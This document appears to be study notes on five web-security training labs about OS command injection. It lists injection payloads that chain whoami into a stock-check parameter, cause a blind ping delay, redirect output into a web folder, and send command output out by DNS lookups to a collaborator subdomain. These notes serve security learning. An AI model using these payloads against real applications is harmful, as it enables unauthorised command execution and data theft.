# Lab 1: OS command injection, simple case

The backend executes `stockreport.pl [productID] [storeID]` to retrieve stock. The application receives `productId=2&storeId=1` as input.

- example payloads: `...storeId=1|whoami`, `...storeId=1;whoami`, `...storeId=1 & whoami &` (may need encoding)
- with `...storeId=1|whoami`, the application executes the stock-check command and pipes the output to `whoami`; since `whoami` is a system command, it ignores the piped stock data and directly returns the current OS user

# Lab 2: Blind OS command injection with time delays

The application receives user feedback and executes a backend shell command without returning any command output in the HTTP response.

- payload: `email=x||ping -c 10 127.0.0.1||` — this makes the application execute `ping` against its loopback adapter; a ~10 second delay in the response confirms the blind command injection

# Lab 3: Blind OS command injection with output redirection

- payload 1: `email=x||whoami>/var/www/images/output.txt||` — redirects the command output into a writable folder
- payload 2: use path (or directory) traversal to read the `output.txt` file

# Lab 4: Blind OS command injection with out-of-band interaction

- payload: `email=x||nslookup+x.BURP-COLLABORATOR-SUBDOMAIN||` — makes the application execute `nslookup`, triggering an out-of-band DNS lookup

# Lab 5: Blind OS command injection with out-of-band data exfiltration

- payload: ``email=||nslookup+`whoami`.BURP-COLLABORATOR-SUBDOMAIN||`` — makes the application execute `nslookup`, with the `whoami` command substitution executed inline as part of the main command, exfiltrating its output via the DNS lookup subdomain
